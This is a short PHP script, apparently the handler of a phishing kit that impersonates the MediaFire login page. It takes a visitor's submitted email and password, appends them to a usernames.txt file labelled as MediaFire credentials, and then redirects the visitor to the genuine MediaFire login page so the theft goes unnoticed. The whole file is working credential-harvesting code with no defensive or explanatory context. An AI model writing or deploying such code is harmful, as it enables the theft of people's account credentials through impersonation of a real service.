<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Mediafire Username: " . $_POST['login_email'] . " Pass: " . $_POST['login_pass'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.mediafire.com/login/');
exit();
?>